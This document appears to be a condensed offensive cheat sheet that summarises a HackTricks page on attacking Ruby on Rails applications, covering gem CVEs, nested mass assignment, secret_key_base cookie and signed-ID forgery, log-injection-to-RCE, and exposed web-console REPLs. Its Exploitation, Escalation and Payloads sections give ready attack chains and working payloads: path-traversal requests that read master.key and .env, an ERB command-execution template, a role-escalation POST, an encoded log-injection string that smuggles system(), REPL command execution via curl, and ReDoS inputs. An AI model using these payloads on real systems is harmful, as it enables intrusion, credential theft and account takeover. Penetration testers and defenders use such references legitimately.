# Ruby / Rails Tricks — Gem CVEs, Mass Assignment, Secret-Key Forgery, Dev Consoles

`network-services-pentesting/pentesting-web/ruby-tricks.md` · **tech** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/ruby-tricks.md)

> Ruby/Rails attack surface: file-upload/template RCE, a cluster of gem CVEs (Active Storage, Rack, REXML, cgi, google_sign_in), nested permit! mass assignment, secret_key_base cookie/signed-ID forgery, log-injection-to-load RCE, and exposed web-console/better_errors REPLs.

## Fire when you see (fingerprints)
- Gemfile.lock listing rails, rack, rexml, cgi, image_processing/mini_magick, google_sign_in, camaleon_cms, web-console, better_errors with vulnerable versions
- Rails cookie names and _session cookies; config/master.key, config/credentials.yml.enc, config/database.yml, config/storage.yml paths
- Params/fields named signed_id, sgid, attachable_sgid, blob_signed_id, record_gid; Action Text/Trix direct-upload blob references
- Response headers x-web-console-session-id and x-web-console-mount-point (/__web_console); /__better_errors routes and BetterErrors-<VER>-CSRF-Token cookie
- MinIO/S3 fingerprints: Server: MinIO, x-amz-* headers, XML error responses
- Nested strong-param objects user[...] profile[...] password[...] account[...]


## Detection
- Inspect Gemfile.lock for vulnerable gem versions (rack <2.2.13/3.0.14/3.1.12 LFI; <3.0.9.1/2.2.8.1 CT ReDoS; <2.2.11/3.0.12/3.1.10 CommonLogger log injection; rexml <3.3.9; cgi <0.3.5.1/0.3.7/0.4.2; rails <7.1.5.2/7.2.2.2/8.0.2.1 Active Storage; google_sign_in <1.3.0)
- Mass assignment: find self-service update endpoints passing a whole nested object to update/update_attributes after permit!; replay legit request appending role/is_admin/status under same prefix
- Signed-ID/SGID hunt: rg -n "find_signed!?\(|locate_signed\(|signed_id\(|to_sgid\(|purpose:|for:" app config lib
- web-console detection: curl -D- a 404 page and grep x-web-console headers; better_errors allow_ip? returns true when request has no client IP
- Rack::Static LFI: encoded traversal against static prefixes; check config.ru for mount


## Exploitation
- File-upload RCE: drop .rb into config/initializers/ (boot eager-load) — CVE-2024-46986 Camaleon arbitrary file write
- Zammad .zpm package install writes ERB mail view (app/views/.../en.html.erb.custom) then password_reset render executes <%= ::File.write('/tmp/x',`id`) %> (CVE-2026-102489)
- Active Storage CVE-2025-24293: blob.variant(params[:t]=>params[:v]) with image_processing+mini_magick → command injection on image host
- Rack::Static CVE-2025-27610 LFI via PATH_INFO encoded traversal → read config/database.yml, .env
- Nested mass assignment via permit! — append password[role]=admin under permitted prefix
- secret_key_base leak → decrypt/forge AES-256-GCM cookies (MessageEncryptor) and forge signed_id/SGID (MessageVerifier) → authz bypass / IDOR / ATO; legacy Marshal sessions → deserialization RCE (Metasploit rails_secret_deserialization)
- Log-injection → RCE: poison log (Rack::CommonLogger CVE-2025-25184 CRLF in REMOTE_USER) then coerce load of the log file via Pathname#cleanpath path smuggling (Ruby load evals any file)
- Exposed web-console REPL: XHR PUT input=`id` to <mount>/repl_sessions/<session-id>; better_errors /eval with JSON csrfToken matching cookie
- ReDoS DoS: rack Content-Type 50k leading spaces; REXML hex char-ref; cgi Cookie.parse / escapeElement


## Escalation
- Authenticated file read (Camaleon download_private_file traversal / Rack::Static LFI) → config/master.key → decrypt credentials.yml.enc → secret_key_base → cookie/session forgery
- secret_key_base → signed_id/SGID forgery: password-reset tokens, invitation flows, permanent blob references, hidden object-resolving fields (IDOR → RCE if located object hits unsafe sink)
- Camaleon admin storage settings → recover S3/MinIO endpoint+keys → enumerate buckets for SSH keys, source, backups, deploy secrets
- google_sign_in CVE-2025-57821: cookie-session injection primitive → malformed persisted redirect passes same-origin check → cross-origin redirect leaks auth token → ATO


## Bypasses
- Camaleon traversal incomplete-fix bypass: local uploader validated path but S3/AWS uploader did not — always test every storage backend not just default
- web-console X-Forwarded-For trust: same-host reverse proxy forwarding without the header makes console see localhost and allow; better_errors allows when no client IP present
- MessageVerifier rotate(): an OLDER leaked secret may still mint valid tokens if fallbacks accepted
- ActiveRecord::SignedId does not expire by default; SGIDs expire after 1 month unless overridden


## Payloads
```
POST /admin/users/5/updated_ajax  _method=patch&password[password]=x&password[password_confirmation]=x&password[role]=admin
<%= ::File.write('/tmp/zammad_rce.txt', `id`) %>  (ERB in installed template)
GET /assets/%2e%2e/%2e%2e/config/database.yml  and  GET /favicon.ico/..%2f..%2f.env  (Rack::Static LFI)
curl 'http://target/admin/media/download_private_file?file=../../../config/master.key' -b cookie.jar
%0A%5D%5B0%5D%3D1%3Bsystem(...)%23%3A%2F%2F..%2F..%2F..%2F..%2Flogs%2Ferror.log  (log-injection→load)
curl -X PUT -H 'X-Requested-With: XMLHttpRequest' --data-urlencode 'input=`id`' http://target/__web_console/repl_sessions/<session-id>
Content-Type: (' '*50000)+'a,'  (rack CVE-2024-25126 ReDoS)
<r>�x41;</r>  (REXML CVE-2024-49761 ReDoS)
```


## Tools
- Metasploit exploit/multi/http/rails_secret_deserialization (legacy Rails 2/3 signed, Rails 4 encrypted cookies)
- ActiveSupport::MessageEncryptor / MessageVerifier (decrypt/forge cookies and signed IDs — Ruby snippet in page)
- aws CLI with custom endpoint_url (MinIO/S3 enumeration)
- binding_of_caller (required by better_errors REPL)


## Notes
- Ruby load evaluates target file content as Ruby regardless of extension — any readable text parsing as Ruby executes
- Marshal RCE needs app to actually deserialize attacker Marshal data; modern JSON cookies don't inherently offer this sink
- purpose/for: scope must match when forging signed IDs — leaked secret alone insufficient with wrong verifier context
- Rotate secret_key_base on compromise to invalidate all cookies


## Related
- deserialization/README.md and ruby-class-pollution.md
- ssti-server-side-template-injection (ERB deferred render)
- parameter-pollution.md#ruby-on-rails-_json
- websocket-attacks (error-based session disclosure that fed Zammad admin session)
